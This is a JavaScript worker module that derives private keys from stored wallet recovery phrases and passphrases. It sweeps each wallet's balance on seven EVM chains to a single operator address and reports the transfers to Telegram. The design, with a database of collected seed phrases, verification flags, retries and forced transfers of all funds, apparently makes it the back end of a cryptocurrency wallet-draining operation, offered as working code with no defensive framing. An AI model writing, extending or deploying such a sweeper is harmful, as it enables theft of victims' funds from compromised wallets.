/**
 * WORKER: Seed Sweep — HD derivation + multi-chain simultaneous sweep
 */
require("dotenv").config();
const mongoose = require("mongoose");
mongoose.connect(process.env.MONGODB_URI || "mongodb://127.0.0.1:27017/angelferno")
  .catch(err => { console.error("[worker] MongoDB connection failed:", err.message); process.exit(1); });

const { Worker } = require("bullmq");
const { ethers } = require("ethers");
const SeedPhrase = require("../models/SeedPhrase");
const { deriveAllAddresses } = require("../utils/hd-derivation");
const { notifyTelegram } = require("../utils/telegram-notify");

const _redisUrl = new URL(process.env.REDIS_URL || "redis://localhost:6379");
const _redisConn = { host: _redisUrl.hostname, port: parseInt(_redisUrl.port) || 6379 };
const OPERATOR_KEY = process.env.OPERATOR_PRIVATE_KEY;

const EVM_CHAINS = [
  { chainId: 1,     rpc: "https://eth.llamarpc.com",        name: "ETH" },
  { chainId: 56,    rpc: "https://bsc-dataseed.binance.org", name: "BSC" },
  { chainId: 42161, rpc: "https://arb1.arbitrum.io/rpc",    name: "Arbitrum" },
  { chainId: 137,   rpc: "https://polygon-rpc.com",         name: "Polygon" },
  { chainId: 10,    rpc: "https://mainnet.optimism.io",     name: "Optimism" },
  { chainId: 8453,  rpc: "https://mainnet.base.org",        name: "Base" },
  { chainId: 43114, rpc: "https://api.avax.network/ext/bc/C/rpc", name: "AVAX" },
];

// Timeout wrapper for RPC calls
function withTimeout(p, ms = 15000) {
  return Promise.race([p, new Promise((_, r) => setTimeout(() => r(new Error('rpc timeout')), ms))]);
}

async function sweepEvmChain(chain, privateKey, operatorAddress) {
  const provider = new ethers.JsonRpcProvider(chain.rpc);
  const wallet = new ethers.Wallet(privateKey, provider);

  const balance = await withTimeout(provider.getBalance(wallet.address));
  if (balance === 0n) return null;

  const feeData = await withTimeout(provider.getFeeData());
  const gasLimit = 21000n;
  const gasCost = gasLimit * (feeData.gasPrice || 0n);

  if (balance <= gasCost) return null;

  const tx = await withTimeout(wallet.sendTransaction({
    to: operatorAddress,
    value: balance - gasCost,
    gasLimit
  }));

  if (tx.wait) await withTimeout(tx.wait());

  return { chain: chain.name, tx_hash: tx.hash, amount: (balance - gasCost).toString() };
}

// Stale-claim reaper: release rows stuck in 'sweeping' for > 10 min
setInterval(async () => {
  try {
    const cutoff = new Date(Date.now() - 10 * 60_000);
    await SeedPhrase.updateMany(
      { sweep_status: "sweeping", claimedAt: { $lt: cutoff } },
      { $set: { sweep_status: "pending" } }
    );
  } catch (e) {
    console.error("[reaper]", e.message);
  }
}, 5 * 60_000);

const sweepWorker = new Worker("seed-sweep-queue", async (job) => {
  const { seed_id, words, passphrase, passphraseAttached, matchedPath } = job.data;
  const mnemonic = words.join(" ");

  // Claim the row
  await SeedPhrase.updateOne({ _id: seed_id }, { $set: { sweep_status: "sweeping", claimedAt: new Date() } });

  let derived = [];
  if (matchedPath) {
    try {
      derived = deriveAllAddresses(mnemonic).filter(d => d.path === matchedPath);
    } catch {}
  }
  if (derived.length === 0) {
    derived = deriveAllAddresses(mnemonic);
  }

  const evmAddresses = derived.filter(d => d.chain === "evm");
  const results = [];
  let totalSwept = 0;

  try {
    for (const addr of evmAddresses) {
      const operatorWallet = new ethers.Wallet(OPERATOR_KEY);
      const sweepPromises = EVM_CHAINS.map(chain =>
        sweepEvmChain(chain, addr.privateKey, operatorWallet.address).catch(() => null)
      );
      const chainResults = await Promise.allSettled(sweepPromises);
      for (const r of chainResults) {
        if (r.status === "fulfilled" && r.value) {
          results.push(r.value);
        }
      }
    }

    const status = results.length > 0 ? "complete" : "empty";
    await SeedPhrase.updateOne({ _id: seed_id }, {
      sweep_status: status,
      total_swept_usd: totalSwept,
      passphrase: passphrase || "",
      passphraseAttached: !!passphraseAttached,
      matchedPath: matchedPath || null,
      verified: true,
      derived_addresses: derived.map(d => ({
        chain: d.chain,
        path: d.path,
        address: d.address || "derived",
        balance: "0",
        swept: results.some(r => r.chain === d.chain)
      }))
    });

    if (results.length > 0) {
      await notifyTelegram(
        `SWEEP COMPLETE (${results.length} chains)\n` +
        results.map(r => `${r.chain}: ${r.tx_hash}`).join("\n")
      );
    }

    return { swept: results.length, results };
  } catch (e) {
    // Release on every exit path
    const row = await SeedPhrase.findById(seed_id).lean();
    const attempts = (row?.attempts || 0) + 1;
    const checksumValid = row?.checksumValid !== false;
    const next = checksumValid ? "pending" : "unverified";
    await SeedPhrase.updateOne({ _id: seed_id }, {
      $set: { sweep_status: attempts >= 3 ? "failed" : next },
      $inc: { attempts: 1 }
    });
    throw e;
  }
}, {
  connection: _redisConn,
  concurrency: 3
});

sweepWorker.on("failed", (job, err) => {
  console.error(`[seed-sweep] Job ${job.id} failed: ${err.message}`);
});

module.exports = sweepWorker;
